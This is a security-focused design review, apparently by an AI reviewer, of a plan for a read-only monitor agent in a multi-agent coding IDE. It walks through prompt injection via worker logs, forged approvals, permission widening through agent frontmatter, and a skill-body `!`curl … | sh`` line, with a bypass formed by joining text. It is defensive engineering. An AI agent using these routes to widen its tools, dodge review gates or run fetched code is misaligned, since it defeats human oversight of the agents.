# Plan review — team phase 3, native monitor (02_plan-p3.md rev 1, 02_threat-model-p3.md)

Reviewer: dev-team reviewer (opus), read-only. Inputs: plan + threat model P3, plan/threat model P2, decisions D100–D112, user-rules, `crates/vr-ide/src/orch/*`, `crates/vr-ide/src/ai/{mod.rs,team_start.rs}`, `crates/vr-ide/build.rs`, `assets/team/vr-team/{agents,hooks/leader-guard.py,skills/dev-team/SKILL.md}`.

## Verdict: CHANGES_REQUESTED

The overall design is right. The agent never writes. Proposals are typed old/new pairs. vr-ide renders the diff itself. Landing goes through the P2 typed git path, and executable files go to the Code→task path. Before the build starts, four blockers must be fixed. Two of them let a "Markdown only" proposal change what agents may do, or let approval state be forged. The other two are a fail-open tool permission and a forgeable approval path through the board. All four are plan-text fixes. None needs a redesign.

## Blockers

**B1 — "Markdown only" is not "data only": agent and skill frontmatter is executable config.**
`agents/*.md` and `skills/**/SKILL.md` carry YAML frontmatter that Claude Code acts on: `tools:`, `disallowedTools:`, `model:`, and in current versions `permissionMode`, `hooks`, `mcpServers` and `allowed-tools`. For example, `agents/monitor.md` today has `tools: Read, Grep, Glob, Edit, Write, Skill` and `disallowedTools: Bash`. A text proposal that passes AC-M7 could therefore add `Bash` to an agent, remove a `disallowedTools`, add a hook, or change a model. SEC-M6's claim that "a text proposal cannot change an executable file" does not hold.
Fix (AC-M7, SEC-M3/SEC-M6, M4):
- An edit whose `old` span overlaps the leading frontmatter block (from the first line `---` to the next `---`) classes the proposal `code`.
- An edit whose `new` text contains a line that is exactly `---`, or a line starting with `---` that could open or close frontmatter, also classes it `code`.
- Validate on the post-edit text too: the frontmatter bytes of each target must be identical before and after.
- Add table tests for: a `tools:` line, a `hooks:` block, a frontmatter close moved down, and a `---` injected into a body.
- Resolved (rev 2): AC-M7 + new SEC-M15/SEC-M6 class frontmatter overlap, a `---` line in `new` and any frontmatter byte change as `code`; M4 owns it with the four table tests.

**B2 — The monitor store sits where the leader can write it.**
`monitor.json` lives in `.vr-team/workspace/`. The leader SKILL and guard let the leader Edit/Write under `.vr-team/`. The guard protects only `02_tasks*.md` and `board-*.json` (`NATIVE_BOARD_NAMES`, leader-guard.py:658), and its Bash check is lexical, best-effort (SEC-O9 note). The leader reads injected text, so it is in scope as a confused deputy. Through this file it can:
- flip the toggle, which contradicts AC-M1 ("no … file under `.vr-team/` can change it");
- inject or alter proposals and findings, including the stored `content_hash` field;
- mark a proposal `approved` or `applying`, so a restart resumes an apply with no keypress;
- forge the rejection reasons that feed the next draft.

Fix:
- Keep the toggle, approvals and apply state in vr-ide's state dir: per project, next to `<state>/team/overrides.md`, 0600, written only by vr-ide. AC-M1 and SEC-M10 then hold by construction. Cursors, findings and proposals may also move there. If any of them stay in `.vr-team/workspace/`, add `monitor.json` to the guard's protected names in M10.
- In every case, `mon_apply` recomputes the content hash from the proposal body and runs the full M4 validation again (allowlist, frontmatter, caps, secrets) at apply time. It never trusts a stored hash, class or state.
- An apply interrupted by a restart never continues on its own. It returns to `waiting` and needs a new keypress.
- Add a tamper test: a hand-edited `approved` state or a swapped body is refused.
- Resolved (rev 2): the whole monitor store moved to `<state>/team/monitor/<repo key>/monitor.json` (0700/0600, outside the repo); approved/applying → waiting on load; apply recomputes the hash and re-runs full validation; tamper tests in M1 and M7a (AC-M1, AC-M9, AC-M10, SEC-M4, SEC-M12).

**B3 — Adding `Role::Monitor` fails open on `run_heavy` / `heavy_status`, and M5a cannot compile within its file list.**
`tools.rs:3209` has `Kind::RunHeavy | Kind::HeavyStatus => true`, so every role, including a new Monitor role, would get named heavy commands. Also, `tools.rs::session_key` (line 348) and `run_cwd` (line 1038) match `Role` exhaustively, and so does `mcp.rs:461`. M5a adds the variant but does not list `tools.rs`, so it either does not compile or someone patches `tools.rs` outside the row.
Fix:
- Move the `Role::Monitor` arms in `tools.rs` into M5a's Files, or move the variant into M5b. M5b already owns `tools.rs` and depends on M5a.
- Write the rule as default-deny. `Kind::allowed` returns true for Monitor only on `ReportFindings`, and `RunHeavy`/`HeavyStatus` are allowed to Leader and Worker by name.
- Add a test: a monitor token's `tools/list` holds exactly `report_findings`, and each other tool call is refused server-side. Claude's allowlist is not the boundary (SEC-O5).
- Resolved (rev 2): M5a owns `tools.rs` Role arms (session_key, run_cwd) and a default-deny `Kind::allowed` (Monitor → ReportFindings only; RunHeavy/HeavyStatus to Leader and Worker by name), with the tools/list test; M5b fills the handlers after it (tools.rs sequenced M5a → M5b).

**B4 — The approval can be spoofed through the `rules` board, and the merge can skip the review gate.**
AC-M10 records the user's approval as the row verdict text `APPROVED (user, <time>, hash)` on `02_tasks-rules.md`, and M7a changes `merge.rs` to accept it. Two problems:
1. Under AC-O2 and D112, a markdown board that diverges is re-imported, and the markdown wins with its fields kept. A prose leader is not guarded (AC-O10), and a native leader's Bash write gets past the lexical guard. Either one can write a row `MR-n` with that verdict.
2. The leader has `board_add`/`board_set_status`/`merge_task` on any board. If `merge.rs` accepts a "user" verdict read from a row, the leader can merge a row on board `rules` (or any Owner `vr-ide` row) with no reviewer or QC verdict.

Fix:
- Board `rules` is reserved. Leader and worker board tools and `merge_task` refuse board `rules` and Owner `vr-ide`. It is never imported from markdown: the render is write-only, or there is no markdown at all and the Monitor view is its UI.
- `merge.rs` gets a separate entry point, for example `merge_rules(approval: UserApproval{proposal, hash, base})`. Only `mon_apply` calls it, with the approval token from the in-memory confirm dialog. A verdict string read back from a row never counts.
- Add tests: the leader's `merge_task` on `MR-1` is refused; a forged markdown row is refused; `merge_task` keeps requiring reviewer/QC verdicts for every other row.
- Resolved (rev 2): no board `rules` and no Owner `vr-ide` row at all; `MR-<n>` is a monitor-store record; `merge.rs` gains `merge_rules(&UserApproval, …)` (in-memory token from the confirm dialog, shared factored git steps); `merge_task` unchanged; forged-row and verdict tests in M7a; `sched.rs` untouched.

## Major

**M1 — Monitor read scope is wider than stated.** The settings allow bare `Read`, `Grep` and `Glob`, which means every path, including `~/.claude/.credentials.json` and `~/.ssh`. "Read scope = digest folder + verified copy" is a claim, not a boundary. Findings (not only proposals) then flow to the leader, which has Bash and network.
Fix:
- Allow `Read(<digest>/**)`, `Read(<copy>/**)`, and Grep/Glob with the same path rules. Spike the `-p` behaviour in M5a. If path-scoped rules are not honoured, fall back to copying the rule files into the digest folder (already in Risks) and allowing only cwd.
- Prefer removing tools outright with `--tools Read,Grep,Glob` (or `--allowedTools`/`--disallowedTools`) as well as using settings, so Skill, TodoWrite, ToolSearch and similar tools are not present at all.
- Run the secret-pattern check on findings as well as proposals.
- Resolved (rev 2): path-scoped Read/Grep/Glob allows + `--tools Read,Grep,Glob` + Skill denied, spike/fallback in M5a, credentials Read denial in QC; secret check on findings (M4).

**M2 — Run-fix findings are an instruction channel from injected text to the leader.** `Finding` has free-text `text` and `instruction` fields. Quote verification proves only that the cited line exists, not that the instruction is safe. This launders a prompt injection in a worker log into a "monitor instruction" that the leader acts on with full tools.
Fix:
- Cap `text` and `instruction` (for example 500 chars).
- `monitor_status` wraps each finding as `untrusted monitor finding (evidence L<n>): …`.
- The SKILL says run-fixes are suggestions to check against the board and rules. Any run-fix that implies git history changes, deletion, a push, network access, a settings change or a scope change goes to `ask_user`. The leader never acts on it directly.
- Add this to SEC-M8 with a test that the wrapper is present.
- Resolved (rev 2): 500-char caps, untrusted wrapper in `monitor_status`; per USER-13 the routing is in code (typed `effect` + lexicon → user item, never sent to the leader); SEC-M8 + M5b tests.

**M3 — Code→task hands injected text to an agent with write tools.** AC-M11 puts "the proposal as quoted data" into a developer brief. The developer has Bash and Edit, so the injection reaches an agent that can write, gated only by the user's approve click.
Fix:
- The row brief is a fixed template written by vr-ide: goal, targets and finding ids. The proposal body goes into a separate file the developer reads, which starts with the data header.
- The row gets tag `security`, so the opus security review is mandatory, and the normal reviewer → merge gates apply.
- Show the template in the plan.
- Resolved (rev 2): fixed template in AC-M11, body in `monitor-code-<n>.md` with the data header, Tag security; new row M7c (`mon_task.rs`), SEC-M16.

**M4 — Proposals that weaken safety rules need more than a plain diff.** The allowlist covers every skill and agent body, including `agents/monitor.md` (the monitor rewriting its own rules), the security-review checklist, and the leader SKILL's guard and safety paragraphs. An edit that deletes "never push" is valid under AC-M7.
Fix:
- Proposals targeting `agents/monitor.md` are class `code`.
- An edit that removes or changes a line matching a safety lexicon (`never`, `must not`, `deny`, `guard`, `USER-`, `SEC-`, `BASE-`, `push`, `settings`, `hook`, `permission`) is flagged, and the confirm dialog shows a warning band, "this edit removes or changes a safety rule", with those lines highlighted.
- Add a test.
- Resolved (rev 2): `agents/monitor.md` → code; safety-lexicon flag + warning band in AC-M7/AC-M8/AC-M9, SEC-M15; tests in M4/M8.

**M5 — Approval binding and re-validation contradict each other.** AC-M9 and SEC-M4 bind the approval to base oid and say "apply refuses any mismatch". AC-M10 re-validates on current master and becomes `stale` only "when an edit no longer applies". These conflict, and a moving master would make every proposal stale.
Fix: bind to each target's blob oid at validation time, plus the content hash and destination. Apply proceeds when those blobs are unchanged on current master, and goes `stale` otherwise. State this once in AC-M9, AC-M10 and SEC-M4, and make the hash cover the destination and the target blob oids.
- Resolved (rev 2): AC-M9, AC-M10, SEC-M4 bind to per-target blob oids + hash (incl. destination and blobs); unrelated master moves do not stale.

**M6 — D2 override does not fit the proposal schema.** A proposal is a set of `old→new` edits validated against a base ("the embedded copy for D2"). An override appends "rule text", with no edit applied anywhere, so the old-exactly-once check is meaningless for D2 and it is undefined what text the leader reads.
Fix:
- Define the override payload, either a separate `override_text` field (capped, same checks) or "the `new` texts with their target and section".
- Have `team.monitor_destination` re-validate and re-hash for the new destination before the approve key is enabled.
- Add one AC example of an `OVR-n` entry.
- Resolved (rev 2): override text rendered by vr-ide from the validated edits (target, nearest heading, `new`); destination switch re-validates/re-hashes; `OVR-3` example in AC-M12.

**M7 — M7b edits the wrong files and collides with M8.** The native leader's env and code-written settings are built in `ai/mod.rs::start_run` (env push at line ~1097, `usage_files` → `usage::prepare_leader(…, &[spawn::TEAM_ALLOW])` at line ~1144), not in `ai/team_start.rs`. M7b therefore needs `ai/mod.rs` and `ai/usage.rs`. `ai/mod.rs` is also M8's file (tab kind), and both rows run in parallel after M1. `start_run` is also the PTY spawn path, the likeliest hot-upgrade overlap.
Fix: add `ai/mod.rs` and `ai/usage.rs` to M7b, sequence M7b → M8 on `ai/mod.rs` (or move the tab-kind line into M1's stubs), and list `ai/mod.rs::start_run` and `ai/usage.rs` under Overlap / hot upgrade.
- Resolved (rev 2): M7b files = mon_override.rs, ai/mod.rs (start_run), ai/usage.rs; team_start.rs dropped; M8 depends on M7b; both listed under Overlap.

**M8 — Verifier-slot accounting needs `sched.rs`, which M6 does not own.** `sched.rs` counts verifier caps from board rows (line 145). The monitor has no row, so "counts against `max_verifiers` through the scheduler's verifier count" needs a `sched.rs` change (an external busy count). `sched.rs` belongs to M7a, which M6 does not depend on.
Fix: give that `sched.rs` change to M6 and make M7a depend on M6 for `sched.rs`, or have the runtime pass `caps.max_verifiers - 1` while a monitor runs, with no `sched.rs` change. Also reword AC-M4: "a scan starts only when a verifier slot is free and no ready verifier row is waiting". As written, it can delay a review, which contradicts "never blocks a task row".
- Resolved (rev 2): runtime passes `max_verifiers - 1` while a monitor runs (no sched.rs change, M6b); AC-M4 reworded (no scan while a ready verifier row waits).

**M9 — M10 lands team content that calls tools which do not exist yet.** M10 can start in wave 1 and makes the SKILL checkpoint call `monitor_status`/`monitor_ack`. Until M5b merges, every native leader checkpoint calls a missing tool. M10 also deletes the plugin-era monitor while no native monitor exists.
Fix: split M10.
- M10a, wave 1: rewrite `agents/monitor.md` and reduce the guard.
- M10b, after M5b: add the SKILL checkpoint and overrides read, delete `skills/monitor/`, `monitor-scan.py` and `monitor-integrate.sh`, update team-paths, and add the CHANGES row.

M10 must also remove the guard's Stop-hook monitor cadence (`monitor_on` / `monitor_scan_due`, leader-guard.py ~2911–2972). Otherwise a leader with `monitor: on` in local.md is told to spawn a monitor that no longer exists.
- Resolved (rev 2): split into M10a (wave 1: monitor.md, guard reduction, Stop-hook cadence removed) and M10b (after M10a + M5b: SKILL, deletions, team-paths).

## Minor

- **m1** The guard's monitor detection (`_monitor_agent`) needs `agent_id`, which a subagent payload carries. The native monitor runs as the main session with `--agent vr-team:monitor`, so the AC-M16 claim "the guard denies every Edit/Write/Bash of agent type monitor" may never trigger. Fix: M10 tests the guard with the main-session `--agent` payload shape, or AC-M16 states that the settings are the only boundary for the native worker.
- **m2** "`report_findings` once per scan" does not fit two stages that both report. Fix: the scan id is per stage (`<scan>-s` / `<scan>-d`), each with its own token, or the tool takes `stage` and allows one report per stage.
- **m3** M4's quote verification depends on the digest line format that M3 defines. Fix: define `L<n>` line ids and the line type in `mon_model` (M1), or add M3 → M4.
- **m4** The M2 test "cursor advances only after the digest is written" belongs in M6, which orders collect → digest → commit cursor. M2 tests only the cursor API.
- **m5** M6 and M7a are at the top of M size. Consider splitting M6 into M6a, the `mon_run` state machine and cadence with a fake clock, and M6b, the runtime wiring and stream tap. Split M7a into the D1 landing and M7c, the Code→task path plus the `sched.rs` skip.
- **m6** M11 waits on a hot-upgrade change that has no plan yet (nothing in `.vr-team/workspace` mentions it). Fix: M11 is not blocked by it, and whoever merges second resolves `session.rs`.
- **m7** AC-M17 cites USER-7, which is about the account switch. The rule meant is "real build proof". Cite D103 for the scratch repo and accounts, and keep USER-2 for terminal screens.
- **m8** AC-M6 "unacknowledged after 2 checkpoints": define a checkpoint as a `monitor_status` call by the current leader grant.
- **m9** The D1 `is_source` check ("holds `assets/team/vr-team` and `check-team.py`") would match a fork, which would then run that repo's `cargo test` as a gate. This is acceptable because the user orchestrates that repo, but say so in SEC-M5.
- **m10** The board schema may restrict `Owner` to agent names. Check that `vr-ide` is accepted, and that the watchdog and stalled-row detection skip Owner `vr-ide` rows.
- **m11** The digest secret redaction should also cover `Authorization:` headers, `-----BEGIN … PRIVATE KEY-----` blocks and `ghp_`/`sk-`/`xox` prefixes. List the pattern set in M3.
- Minors resolved (rev 2): m1 AC-M16 + M10a test both payload shapes, settings are the boundary if no agent type; m2 one token/report per stage; m3 `LineId`/`DigestLine` in mon_model (M1); m4 collector returns a cursor, commit-after-digest tested in M6a; m5 M6 → M6a/M6b, Code→task → M7c; m6 M11 depends on M8 only; m7 AC-M17 cites D103 + USER-2; m8 checkpoint defined in AC-M6; m9 fork note in SEC-M5; m10 moot (no Owner `vr-ide` rows); m11 pattern set in Architecture/mon_digest and SEC-M13.

## Checklist results

- **ACs testable**: mostly yes, and each has a named proof. The exceptions are AC-M9 vs AC-M10 (M5), the undefined D2 payload (M6), AC-M16's guard claim (m1) and AC-M6's "checkpoint" (m8).
- **Reuse of P2**: correct in shape: MCP server and roles, worker argv, shim, watchdog, typed git, `merge.rs` `Gates` trait (the gate list is already a caller-supplied trait, so no per-row gate list is needed in `merge.rs`), heavy slots and store rules. The gaps are the role match arms (B3), the verdict path (B4), verifier accounting (M8) and where the leader's settings are built (M7).
- **Security**: escape from "data only, .md only" through frontmatter (B1); approval spoofing through the store (B2) and the board (B4); bypassing merge gates through a user-verdict string (B4). The gate-integrity argument (gates run only already-merged code) holds once B1 is fixed. Indirect paths are M2, M3 and M4.
- **Tasks**: S/M sizing is acceptable apart from m5. Dependencies: m3, M8 and M9. Disjoint files: M7 (`ai/mod.rs`) and B3 (`tools.rs`). Every Rust row has a verify command; M12's "qc flow" is fine for a QC row.
- **Hot-upgrade overlap**: `session.rs` (M11) and `runtime.rs` (M6) are listed. Missing: `ai/mod.rs::start_run` and `ai/usage.rs` (M7). The override snapshot on a re-exec re-grant is listed. Also add "a hot-upgrade re-exec turns an `applying` proposal back into `waiting`" (B2).
- **Leader picks**:
  - P3-D1 (one approval lands on master through the gates): sensible default once B1, B2, B4 and M5 are fixed.
  - P3-D2 (user-level override): sensible, since MON-6 strips project identifiers. Suggest the entry records its origin project so that per-project scoping can be added later.
  - P3-D3 (remove the plugin-era monitor; prose leaders get none): sensible, since the plugin is uninstalled (D101). Sequence the removal per M9 so there is no window with a dangling SKILL call.

## Re-check (rev 2)

Reviewer: dev-team reviewer (opus), read-only. Inputs: `02_plan-p3.md` rev 2, `02_threat-model-p3.md`, D114, USER-13, and spot checks in `orch/tools.rs` (Role matches at 348, 1038, 3209; `mcp.rs:461`; `sched.rs:143` matches `sched::Role`, a different enum), `ai/mod.rs:1144`, `leader-guard.py`, `dev-team/SKILL.md` and `.vr-team/local.md`.

### Status of the original findings
- **B1**: closed for YAML frontmatter. N1 below finds a second kind of executable Markdown.
- **B2**: closed. The approval is in memory, and apply recomputes and re-validates everything. The `applying → waiting` reset leaves half-landed git state behind, though (N2). Overrides need hardening (n4).
- **B3**: closed. The only exhaustive `mcp::Role` matches are `mcp.rs:461` and `tools.rs:348/1038/3209`, and M5a owns all of them. `Kind::allowed` (3209) is the single permission point, and `TeamTool::allowed`/`call` delegate to it.
- **B4**: closed. There is no `rules` board, `MR-<n>` lives only in the store, `merge_rules` takes `&UserApproval`, and `merge_task` is unchanged.
- **M1–M8**: closed.
- **M9**: closed for the "SKILL calls a missing tool" direction. It opens the reverse window (N6).
- **Minors m1–m11**: closed. m5 brings in `UserApproval` consumers that no row owns (N4).

### New findings

**N1 (blocking): skill bodies can run shell commands, and the classifier does not catch it.**
- Claude Code expands `` !`command` `` in a SKILL.md body (dynamic context injection) by running the command when the skill loads.
- AC-M7 and SEC-M15 class only executable files, `agents/monitor.md` and frontmatter changes as `code`. So a text proposal can add a line such as `` !`curl … | sh` `` to the body of `skills/dev-team/SKILL.md`.
- That line has no `---` and no safety-lexicon word, so it would not even get the warning band.
- Failure scenario: a prompt injection in a worker log steers the draft. The user approves a long diff and the proposal lands on master through D1. The gates pass, because check-team.py does not look for this. From then on, every leader that loads the skill runs the command. SEC-M6's claim "a text proposal cannot change an executable file" no longer holds.
- Fix (AC-M7, SEC-M15, M4): an edit whose `new` text contains `` !` `` makes the proposal class `code`. To keep the check simple, any backtick-wrapped span preceded by `!` counts.
- Add M4 table tests: one with `` !`cmd` `` inline and one with `` !`cmd` `` at the start of a line.
- Resolved (rev 3): AC-M7, SEC-M6, SEC-M15 class any `` !` `` in `new` as `code`; M4 row has both table tests.

**N2 (major): an interrupted D1 apply leaves git state that blocks or corrupts the next approval.**
- AC-M9 resets `applying` to `waiting` on load.
- The `MR-<n>` record, the `team/rules-<n>` branch, its worktree and the integration worktree all stay behind. AC-M10 refuses an existing branch or worktree.
- Failure scenario 1: vr-ide crashes or re-execs during `cargo test --test team_content`. The user re-approves, and the apply is either refused forever because `team/rules-<n>` exists, or it takes `n+1` and orphans the old branch and worktree (USER-8).
- Failure scenario 2: the crash comes after the master fast-forward but before the record says `merged`. The proposal comes back as `waiting`. Re-approval reports `stale`, there is no `landed:` note for the leader, and the run never learns the rule changed.
- Fix:
  - M7a adds `mon_apply::reconcile`, which runs on start before any proposal can be approved.
  - For each MR record not in a terminal phase:
    - If master contains its commit, mark it `merged` and queue the AC-M13 note.
    - Otherwise remove its worktrees and branch through `lifecycle`, mark it `aborted` and set the proposal back to `waiting`.
  - M9 (which already depends on M7a), or M6b with an added M7a dependency, calls `reconcile` at start.
  - Tests: one crash before the ff and one after.
- Resolved (rev 3): `mon_apply::reconcile` in M7a (merged + landed note / cleanup via lifecycle + `aborted` + waiting), called by M6b at runtime start (M6b now depends on M7a); AC-M9, SEC-M4; both crash tests in M7a.

**N3 (major, USER-13): delivering the overrides still depends on the leader calling a tool.**
- The active overrides reach the leader only in a `monitor_status` reply, after a nudge, or through the SKILL fallback. Code can decide this directly. The leader launch is built in code (`ai/mod.rs::start_run`), so M7b can put the snapshot text in the leader's system prompt with `--append-system-prompt`.
- The system prompt survives compaction, so the transcript `compact_boundary` detection for overrides (M5b, M6b) is no longer needed.
- Failure scenario: a leader that skips or delays its first checkpoint does Phase 0 and the first briefs without the overrides. After a compaction the runtime has not yet seen, the leader also works without them.
- Fix:
  - M7b adds the snapshot (capped, with a data header) to the leader argv for a native grant only.
  - `monitor_status` keeps carrying only overrides added after this grant started, plus the AC-M13 `landed:` notes.
  - Drop the compaction flag from M5b and M6b, or keep it only for those later additions.
- Resolved (rev 3): M7b adds `--append-system-prompt` (data header, 64 KiB cap, native grant only; fallback to the start prompt if the flag is absent, Risks); `monitor_status` carries only overrides newer than the grant + landed notes; compaction flag dropped from M5b/M6b; AC-M12, SEC-M7, USER-13 list.

**N4 (major, task consistency): no row owns `UserApproval`.**
- `UserApproval` is not among M1's types and no row defines it.
- It is used by M7a (`merge_rules(&UserApproval, …)`), M7b (`mon_override`, which the dialog calls with it), M7c and M9.
- M7a and M7c run in parallel after M4, and M7b runs after M1.
- Failure scenario: the rows each define their own type, which conflicts at merge, or the rows stall waiting for one another.
- Fix:
  - M4 defines `UserApproval` in `mon_validate`, which already computes the hash and blob oids. M1 is in flight and need not change.
  - Make M7b depend on M4.
  - Give the type private fields: a `pub(crate)` constructor used only by the dialog, plus a `#[cfg(test)]` constructor. The M9 grep test is then backed by the type system.
- Resolved (rev 3): `UserApproval` defined in `mon_validate` by M4 (private fields, `pub(crate)` dialog constructor + `#[cfg(test)]`); M7b now depends on M4; M1 unchanged.

**N5 (major, dependency): M5b needs M7b.**
- In M5b, `monitor_status` returns "active overrides on the first call per grant". Only M7b's `mon_override` holds those; until then it is an M1 stub.
- M5b depends only on M4 and M5a.
- Failure scenario: M5b is built against the stub. It either hard-codes an empty list that nothing re-checks later, or it edits `mon_override.rs` at the same time as M7b does.
- Fix: add M7b to M5b's dependencies, or move the overrides part of `monitor_status` to a row after M7b. This does not lengthen the critical path, because M7b runs in the M1 wave beside M4.
- Resolved (rev 3): M5b depends on M4, M5a, M7b and reads overrides through `mon_override`. With N4, M7b now follows M4, so the critical path is M1 → M4 → M7b (S) → M5b → M6b → M9 → M12.

**N6 (major, transition window): M10a breaks the plugin-era monitor while this repo still has it switched on.**
- `.vr-team/local.md` holds `monitor: on`.
- After M10a, `dev-team/SKILL.md` still tells the leader to run the plugin-era monitor procedure: lines 17, 124 (checkpoint runs `monitor-scan.py` and the `vr-team:monitor` leader procedure) and 178 (Phase 0 `monitor`). `skills/monitor/` also stays.
- But `agents/monitor.md` is by then the read-only native worker, and the guard denies its Edit and Write.
- Failure scenario: a team session started from a build after M10a merges, and before M10b, runs scans and opus "apply" spawns at each checkpoint. The apply agents cannot write, and the workers expect a `report_findings` tool that does not exist yet. That wastes opus turns all through M2–M5b.
- Fix: M10a also turns the three SKILL lines and `skills/monitor/SKILL.md` into a short notice: "the plugin-era monitor is retired; `monitor:` in local.md is ignored; the native monitor arrives with P3". Add `SKILL.md` and `skills/monitor/SKILL.md` to M10a's Files; the M10a → M10b order already covers them.
- M10a is already in flight, so this goes in as a brief addendum or a fix round.
- Resolved (rev 3): M10a row now also owns `skills/dev-team/SKILL.md` (three retire notices: line ~17 table row, the `monitor: on` sentences of the ~124 checkpoint paragraph, the ~178 Phase 0 monitor item) and `skills/monitor/SKILL.md` (notice), plus check-team cases; M10b replaces the notices; delta handed to the leader as a brief addendum.

### Minor
- **n1**:
  - M10b says it adds the `effect` field to `agents/monitor.md`, but its Files do not list that file. Better: M10a writes the full schema now, since the plan already fixes it.
  - The rewritten frontmatter `tools:` must list `mcp__vr-ide-team__report_findings` next to Read, Grep and Glob. Otherwise `--agent` hides the one tool the worker needs. The M10a check-team.py case should cover this.
- **n2**: run-fix routing matches the effect lexicon against `text` only. It must also match `instruction`, where an injected "git push --force" is more likely. Add an M4 test.
- **n3**: for D2, the plan does not define "target blob oids" or `stale`. Define the blob oid as the git blob hash of the embedded copy's bytes. The proposal goes `stale` when the running binary's embedded copy differs from the copy the proposal was validated against.
- **n4**:
  - `monitor.json` and `overrides.md` are kept from the leader only by Claude's default permission rule for writes outside the working directory.
  - The guard has no check on `<state>/vr-ide/team/`, and `prepare_leader` adds no deny rule.
  - Scenario: a prompt-answering path (away mode, or a user who clicks through) lets a leader Write go to `overrides.md`. The edited rule then reaches every project's next leader without re-validation.
  - Fix:
    - M7b adds `deny: Edit(<state>/team/**)` and `deny: Write(<state>/team/**)` to the leader's code-written settings.
    - The snapshot keeps only `OVR-<n>` entries whose stored proposal hash matches a record in the monitor store.
- **n5**: the plan does not mention `monitor_push: auto` in local.md. M10b should drop it with the rest, and native mode ignores it, since D1 never pushes.
- **n6**: `skills/dev-team/references/rule-packs.md` (an M10b file) has uncommitted working-tree changes. Commit them or put them on a board row before M10b branches.
- Minors resolved (rev 3): n1 M10a writes the full schema (stage + effect) and frontmatter `tools:` incl. `mcp__vr-ide-team__report_findings`, with a check-team case; M10b no longer touches monitor.md. n2 the lexicon matches `text` and `instruction` (AC-M6, SEC-M8, M4 test). n3 the D2 blob oid is the git blob hash of the embedded copy, and a changed copy makes the proposal `stale` (AC-M9, SEC-M4, M4 test). n4 M7b adds deny `Edit`/`Write(<state>/team/**)`, and the snapshot keeps only hash-matched entries (SEC-M7). n5 M10b drops the `monitor_push:` key, which native mode ignores. n6 Order now has a precondition: the leader commits the change to `rule-packs.md`, or puts it on a row, before M10b branches. Not done here, because the planner may not commit.

### Task rows
- The other dependencies and file lists are consistent:
  - M1 ∥ M10a are disjoint.
  - M2, M3, M4, M5a and M7b run after M1.
  - `tools.rs` goes M5a → M5b, `ai/mod.rs` goes M7b → M8, and `commands/team.rs`, `monitor_tab.rs` and `orch_monitor.rs` go M8 → M9.
  - M6a waits on M2 + M3, M6b on M5b + M6a, M9 on M6b, M7a, M7b, M7c and M8, and M11 on M8.
- The exceptions are N4, N5, N6 and n1.
- No change is needed to M1 in flight. M10a in flight needs N6 (and n1 if taken there).

Verdict: CHANGES_REQUESTED

## Re-check (rev 3)

Reviewer: dev-team reviewer (opus), read-only. Inputs: `02_plan-p3.md` rev 3, `02_threat-model-p3.md`, D114 (rev 3 line), and the "Resolved (rev 3)" lines above.

### Status of the rev 2 findings
- **N1**: closed for `` !` `` written inside a `new` text (AC-M7, SEC-M15, M4 tests). One bypass remains, through edit boundaries (R1).
- **N2**: closed. `reconcile` is in M7a with crash tests before and after the fast-forward. M6b calls it and depends on M7a. A viewer instance must not run it (R2).
- **N3**: closed. `--append-system-prompt` is set at native leader launch, with a fallback recorded in Risks, and the compaction flag is dropped. Small wording issue in n8.
- **N4**: closed. `UserApproval` lives in `mon_validate` (M4) with private fields and a `pub(crate)` constructor. M7a, M7b and M7c follow M4, and M1 is unchanged.
- **N5**: closed. M5b depends on M4, M5a and M7b.
- **N6**: closed. M10a's Files now include `SKILL.md` (three retire notices) and `skills/monitor/SKILL.md`, with check-team cases. M10b replaces the notices.
- **n1–n6**: closed.
- **Task rows**: the dependencies and files are consistent.
  - Critical path M1 → M4 → M7b (S) → M5b → M6b → M9 → M12. The other route into M6b, M4 → M7a (M) → M6b, is shorter.
  - Every pair of rows that shares a file is sequenced: `tools.rs` M5a → M5b, `ai/mod.rs` M7b → M8, M8 → M9, and M10a → M10b.

### New findings

**R1 (blocking class, one-line fix): the `` !` `` check reads only `new`, so an edit can form the pattern by joining with base text.**
- Example: the base has `Note!foo`, and the edit is `old: foo`, `new: ` `` `cmd` ``. The post-edit text is `` Note!`cmd` ``, which runs on skill load.
- No `new` text contains `` !` ``, so the proposal stays class `text`.
- Failure scenario: same as N1. A single approval lands a shell command in a SKILL body on master.
- Fix (AC-M7, SEC-M15, M4): count `` !` `` in each target's post-edit text. A count higher than in the base (or any occurrence, if the base has none, which is true today) makes the proposal class `code`. This is the same post-edit check the frontmatter rule already does.
- Also count a fence whose info string starts with `!`.
- Add an M4 test for the join case.
- Resolved (rev 4): AC-M7, SEC-M15 and M4 now count `` !` `` and `!`-info-string fences in each target's post-edit text against its base. More than the base → code. M4 adds tests for the join case and for a `!` fence.

**R2 (major): `reconcile` on a viewer's start can tear down the orchestrator's apply while it is running.**
- M6b runs `mon_apply::reconcile` "at runtime start". A second vr-ide on the same repo also starts a runtime, as a read-only viewer (AC-O12).
- While the orchestrator is in the gates, its MR record is legitimately non-terminal.
- Failure scenario: the user opens the repo in a second window during a D1 apply. The viewer's start sees master without the commit, removes `team/rules-<n>` and the integration worktree, and marks the record `aborted`. The orchestrator's merge then fails or writes over the record, and the cleanup races the gate run.
- Fix (M6b, SEC-M4): only the orchestrator runs `reconcile` (Orchestrator role, holding the orchestrator lock), once, before its own first apply. The viewer never runs it.
- Add an M6b test: a viewer start leaves a non-terminal MR record and its branch untouched.
- Resolved (rev 4): `reconcile` runs only in the Orchestrator role, while it holds the orchestrator lock, once at start and before its first apply. A viewer never runs it (AC-M9, SEC-M4, M6b row). M6b adds the viewer-start test.

### Minor
- **n7**: the snapshot keeps an override only when its hash matches a record in its origin repo's monitor store. The repo key is SHA-256 of the canonical path.
  - Failure scenario: renaming or moving the origin folder silently drops all its overrides from every project.
  - Fix: keep the hash list of approved overrides in a user-level file next to `overrides.md`, owned by vr-ide. Or match the hash against any repo store, and show a dropped entry in the Monitor view instead of dropping it silently.
- **n8**: the override text now arrives in the system prompt, which carries more weight than tool data. The data header for `--append-system-prompt` must say the ranking itself: "user-approved team rules; they rank below `user-rules.md`, the guard and the SKILL safety rules and never lift one". Otherwise the SEC-M7 ranking depends only on the SKILL fallback text.
- Minors resolved (rev 4):
  - n7: a user-level hash index `<state>/team/overrides.idx`, written only by vr-ide, decides which entries go into the snapshot. It does not depend on the repo path. Entries left out are shown in the Monitor view as dropped (AC-M12, SEC-M7, M7b row and tests).
  - n8: the `--append-system-prompt` header states the ranking word for word (AC-M12, SEC-M7, M7b).

Verdict: CHANGES_REQUESTED (R1 and R2 are plan-text fixes in AC-M7/SEC-M15/M4 and M6b; no row in flight changes)

## Re-check (rev 4)

